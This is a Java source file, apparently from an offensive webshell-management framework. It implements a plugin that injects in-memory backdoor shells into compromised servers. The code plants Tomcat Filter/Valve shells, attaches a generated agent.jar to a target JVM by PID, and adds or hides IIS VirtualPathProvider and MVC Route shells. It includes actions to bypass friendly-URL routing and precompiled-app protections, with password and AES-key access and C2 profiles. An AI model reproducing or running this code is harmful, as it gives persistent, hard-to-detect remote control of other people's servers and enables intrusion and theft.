package core.web.plugin.impl;

import core.ApplicationContext;
import core.Encoding;
import core.c2profile.C2Generate;
import core.c2profile.C2ProfileContext;
import core.c2profile.C2ProfileLoader;
import core.c2profile.cryption.CryptionContext;
import core.c2profile.template.JavaMemoryShellTemplate;
import core.imp.Payload;
import core.shell.ShellEntity;
import core.web.plugin.WebPlugin;
import core.web.session.ShellSession;
import java.io.InputStream;
import java.nio.charset.StandardCharsets;
import java.util.Arrays;
import java.util.HashMap;
import java.util.LinkedHashMap;
import java.util.LinkedList;
import java.util.List;
import java.util.Map;
import shells.plugins.java.JarLoader;
import shells.plugins.java.MemoryShellInject;
import util.functions;
import util.http.Parameter;
import util.http.ReqParameter;

/**
 * Headless MemoryShell injector supporting Java (Tomcat Filter/Valve/C2Profile/Agent) and C# IIS/MVC shells.
 */
public final class MemoryShellPlugin implements WebPlugin {

    @Override
    public String getId() {
        return "memory_shell";
    }

    @Override
    public String getName() {
        return "内存马管理 (MemoryShell)";
    }

    @Override
    public String getCategory() {
        return "memshell";
    }

    @Override
    public String getDescription() {
        return "Java Tomcat Filter/Valve/Agent 内存马注入与 JVM 枚举，以及 C# IIS VirtualPathProvider/Route 内存马管理";
    }

    @Override
    public List<String> getSupportedPayloads() {
        return Arrays.asList("JavaDynamicPayload", "CSharpDynamicPayload");
    }

    @Override
    public List<Map<String, Object>> getSchemaFields() {
        return Arrays.asList(
                WebPlugin.field("action", "操作动作", "select", "inject_container", true,
                        Arrays.asList("inject_container", "list_vm", "inject_agent",
                                "cs_add_shell", "cs_list_shell", "cs_remove_shell",
                                "cs_bypass_friendly_url", "cs_bypass_precompiled"),
                        null, null),
                WebPlugin.field("shellType", "内存马类型", "select", "TOMCAT_FILTER_AES_BASE64", false,
                        Arrays.asList("TOMCAT_FILTER_AES_BASE64", "TOMCAT_VALVE_AES_BASE64",
                                "TOMCAT_FILTER_AES_BASE64_PROFILE", "TOMCAT_VALVE_AES_BASE64_PROFILE",
                                "CSHARP_AES_BASE64_VirtualPathProvider", "CSHARP_AES_BASE64_Route",
                                "CSHARP_C2_VirtualPathProvider", "CSHARP_C2_Route"),
                        null, null),
                WebPlugin.field("password", "连接密码", "text", "pass", false, null, "内存马连接密码", null),
                WebPlugin.field("secretKey", "连接密钥", "text", "key", false, null, "内存马连接密钥", null),
                WebPlugin.field("c2Profile", "C2 Profile (Profile/Agent 模式必填)", "text", "", false, null, "profile 名称", null),
                WebPlugin.field("pid", "目标 JVM PID (inject_agent 用)", "text", "", false, null, "先通过 list_vm 获取", null),
                WebPlugin.field("targetIndex", "C# 卸载目标 Index (cs_remove_shell)", "text", "", false, null, null, null),
                WebPlugin.field("targetFullName", "C# 卸载目标 FullName (cs_remove_shell)", "text", "", false, null, null, null)
        );
    }

    @Override
    public Map<String, Object> execute(ShellSession session, Map<String, Object> params) throws Exception {
        ShellEntity sh = session.ensureInitialized();
        String payloadName = sh.getPayload() == null ? "" : sh.getPayload();
        String action = str(params, "action", payloadName.contains("CSharp") ? "cs_list_shell" : "inject_container");

        if (payloadName.contains("CSharp")) {
            return execCSharp(session, sh, action, params);
        }
        if (payloadName.contains("Java")) {
            return execJava(session, sh, action, params);
        }
        throw new UnsupportedOperationException("MemoryShell not supported for payload: " + payloadName);
    }

    private Map<String, Object> execJava(ShellSession session, ShellEntity sh, String action, Map<String, Object> params) throws Exception {
        Payload pl = sh.getPayloadModule();
        Encoding enc = Encoding.getEncoding(sh);
        Map<String, Object> out = new LinkedHashMap<String, Object>();

        if ("list_vm".equalsIgnoreCase(action)) {
            ensureAgentInject(sh, pl);
            byte[] res = pl.evalFunc("plugin.AgentInject", "listVirtualMachine", new ReqParameter());
            Parameter parsed = Parameter.deserialize(res);
            if (parsed == null) {
                throw new IllegalStateException(res == null ? "Empty response from listVirtualMachine" : enc.Decoding(res));
            }
            int count = Integer.parseInt(parsed.getParameterString("count"));
            LinkedList<HashMap<String, String>> vms = new LinkedList<HashMap<String, String>>();
            StringBuilder sb = new StringBuilder();
            for (int i = 0; i < count; i++) {
                Parameter item = parsed.getParameter(String.valueOf(i));
                if (item == null) continue;
                HashMap<String, String> vm = new LinkedHashMap<String, String>();
                String id = item.getParameterString("id");
                String name = item.getParameterString("name");
                String display = item.getParameterString("displayName");
                vm.put("id", id == null ? "" : id);
                vm.put("name", name == null ? "" : name);
                vm.put("displayName", display != null ? display : (name == null ? "" : name));
                vms.add(vm);
                sb.append("id=").append(vm.get("id"))
                        .append(" name=").append(vm.get("name"))
                        .append(" display=").append(vm.get("displayName"))
                        .append('\n');
            }
            out.put("vms", vms);
            out.put("output", sb.toString());
            return out;
        }

        if ("inject_agent".equalsIgnoreCase(action)) {
            String pid = str(params, "pid", "");
            String profileName = str(params, "c2Profile", "");
            if (pid.isEmpty() || profileName.isEmpty()) {
                throw new IllegalArgumentException("pid and c2Profile are required for inject_agent");
            }
            validateProfileName(profileName);
            String profileYaml = ApplicationContext.getC2Profile(profileName);
            if (profileYaml == null) throw new IllegalArgumentException("C2Profile not found: " + profileName);
            CryptionContext c2Ctx = C2ProfileLoader.loadC2Profile(profileYaml, "JavaDynamicPayload");
            JavaMemoryShellTemplate tpl = new JavaMemoryShellTemplate(
                    c2Ctx.getC2ProfileContext(), "JavaDynamicPayload", "agent.jar", new HashMap<>());
            byte[] agentJar;
            try {
                agentJar = tpl.generate();
            } catch (Throwable t) {
                throw (t instanceof Exception) ? (Exception) t : new RuntimeException(t);
            }
            if (agentJar == null || agentJar.length == 0) {
                throw new IllegalStateException("Generated empty agent.jar");
            }
            ensureAgentInject(sh, pl);
            if (!pl.uploadFile("mem://agent", agentJar)) {
                throw new IllegalStateException("Failed to upload mem://agent");
            }
            boolean ok;
            try {
                ReqParameter rp = new ReqParameter();
                rp.add("id", pid);
                byte[] res = pl.evalFunc("plugin.AgentInject", "inject", rp);
                String msg = res == null ? "" : enc.Decoding(res);
                ok = "ok".equals(msg);
                if (!ok) {
                    throw new IllegalStateException(msg.isEmpty() ? "Agent injection failed" : msg);
                }
            } finally {
                try { pl.deleteFile("mem://agent"); } catch (Throwable ignored) {}
            }
            out.put("injected", ok);
            out.put("output", "Agent injected into JVM pid=" + pid);
            return out;
        }

        // inject_container
        String shellType = str(params, "shellType", "TOMCAT_FILTER_AES_BASE64");
        validateShellType(shellType);
        String password = str(params, "password", "pass");
        String secretKey = str(params, "secretKey", "key");
        String keyHash = functions.md5(secretKey).substring(0, 16);
        String clsName = String.format("x.%s", shellType);

        byte[] bytes;
        if (shellType.endsWith("_PROFILE")) {
            String profileName = str(params, "c2Profile", "");
            if (profileName.isEmpty()) throw new IllegalArgumentException("c2Profile is required for " + shellType);
            validateProfileName(profileName);
            String profileYaml = ApplicationContext.getC2Profile(profileName);
            if (profileYaml == null) throw new IllegalArgumentException("C2Profile not found: " + profileName);
            try (InputStream in = MemoryShellPlugin.class.getResourceAsStream("/shells/plugins/java/assets/" + shellType + ".javax")) {
                if (in == null) throw new IllegalStateException("Missing template for " + shellType);
                byte[] javax = functions.readInputStreamAutoClose(in);
                CryptionContext c2Ctx = C2ProfileLoader.loadC2Profile(profileYaml, "JavaDynamicPayload");
                C2ProfileContext ctx = c2Ctx.getC2ProfileContext();
                ctx.c2Profile.enabledCustomGenerate = true;
                ctx.c2Profile.customGenerate = new C2Generate();
                ctx.c2Profile.customGenerate.customGenerateContent = javax;
                ctx.c2Profile.customGenerate.customGenerateSuffix = "java";
                try {
                    bytes = new JavaMemoryShellTemplate(ctx, "JavaDynamicPayload", "tomcat.class", new HashMap<>()).generate();
                } catch (Throwable t) {
                    throw (t instanceof Exception) ? (Exception) t : new RuntimeException(t);
                }
            }
        } else {
            try (InputStream in = MemoryShellPlugin.class.getResourceAsStream("/shells/plugins/java/assets/" + shellType + ".classs")) {
                if (in == null) throw new IllegalArgumentException("Unknown Java memory shell type: " + shellType);
                bytes = functions.readInputStreamAutoClose(in);
            }
        }

        if (!pl.include(clsName, bytes)) {
            throw new IllegalStateException("Failed to include memory shell class: " + clsName);
        }
        ReqParameter rp = new ReqParameter();
        rp.add("pass", password);
        rp.add("secretKey", keyHash);
        byte[] result = pl.evalFunc(clsName, "run", rp);
        out.put("shellType", shellType);
        out.put("output", result == null ? "" : enc.Decoding(result));
        return out;
    }

    private Map<String, Object> execCSharp(ShellSession session, ShellEntity sh, String action, Map<String, Object> params) throws Exception {
        Payload pl = sh.getPayloadModule();
        String shellType = str(params, "shellType", "CSHARP_AES_BASE64_VirtualPathProvider");
        boolean isRoute = shellType.toUpperCase().contains("ROUTE");
        String clsName = isRoute ? "RouteManage.Run" : "VirtualPathProviderManage.Run";
        String asset = isRoute
                ? "/shells/plugins/csharp/assets/MVCRouteMemoryShell.dll"
                : "/shells/plugins/csharp/assets/memoryShell.dll";

        try (InputStream in = MemoryShellPlugin.class.getResourceAsStream(asset)) {
            if (in == null) throw new IllegalStateException("Missing asset: " + asset);
            byte[] dll = functions.readInputStreamAutoClose(in);
            if (!session.ensureIncluded(clsName, dll)) {
                throw new IllegalStateException("Failed to include " + clsName);
            }
        }

        ReqParameter rp = new ReqParameter();
        String evalMethod;
        if ("cs_add_shell".equalsIgnoreCase(action)) {
            String password = str(params, "password", "pass");
            String secretKey = str(params, "secretKey", "key");
            rp.add("password", password);
            rp.add("key", functions.md5(secretKey).substring(0, 16));
            rp.add("action", "addShell");
            evalMethod = "addShell";
        } else if ("cs_remove_shell".equalsIgnoreCase(action)) {
            rp.add("action", "removeShell");
            rp.add("targetIndex", str(params, "targetIndex", "0"));
            rp.add("targetFullName", str(params, "targetFullName", ""));
            evalMethod = "removeShell";
        } else if ("cs_bypass_friendly_url".equalsIgnoreCase(action)) {
            rp.add("action", "bypassFriendlyUrlRoute");
            evalMethod = "bypassFriendlyUrlRoute";
        } else if ("cs_bypass_precompiled".equalsIgnoreCase(action)) {
            rp.add("action", "bypassPrecompiledApp");
            evalMethod = "bypassPrecompiledApp";
        } else {
            rp.add("action", "listShell");
            evalMethod = "listShell";
        }

        byte[] res = pl.evalFunc(clsName, evalMethod, rp);
        Map<String, Object> out = new LinkedHashMap<String, Object>();
        out.put("action", evalMethod);
        out.put("output", res == null ? "" : new String(res, StandardCharsets.UTF_8));
        return out;
    }

    private static void ensureAgentInject(ShellEntity sh, Payload pl) throws Exception {
        JarLoader jl = new JarLoader();
        jl.init(sh);
        if (!jl.hasClass("sun.tools.attach.HotSpotAttachProvider")) {
            try (InputStream in = MemoryShellInject.class.getResourceAsStream("assets/GenericAgentTools.jar")) {
                if (in == null) {
                    throw new IllegalStateException("Missing GenericAgentTools.jar resource");
                }
                byte[] toolsJar = functions.readInputStreamAutoClose(in);
                if (!jl.loadJar(toolsJar) || !jl.hasClass("sun.tools.attach.HotSpotAttachProvider")) {
                    throw new IllegalStateException("Failed to load GenericAgentTools.jar / HotSpotAttachProvider on target JVM");
                }
            }
        }
        try (InputStream in = MemoryShellInject.class.getResourceAsStream("assets/AgentInject.classs")) {
            if (in == null) {
                throw new IllegalStateException("Missing AgentInject.classs resource");
            }
            byte[] agentInjectBytes = functions.readInputStreamAutoClose(in);
            if (!pl.include("plugin.AgentInject", agentInjectBytes)) {
                throw new IllegalStateException("Failed to include plugin.AgentInject");
            }
        }
    }

    private static String str(Map<String, Object> m, String k, String def) {
        Object v = m == null ? null : m.get(k);
        return (v == null || String.valueOf(v).trim().isEmpty()) ? def : String.valueOf(v).trim();
    }

    private static void validateProfileName(String name) {
        if (name == null || !name.matches("^[A-Za-z0-9_-]{1,64}$")) {
            throw new IllegalArgumentException("Invalid c2Profile name");
        }
    }

    private static void validateShellType(String shellType) {
        if (shellType == null || !shellType.matches("^[A-Za-z0-9_]{1,64}$")) {
            throw new IllegalArgumentException("Invalid shellType");
        }
    }

}
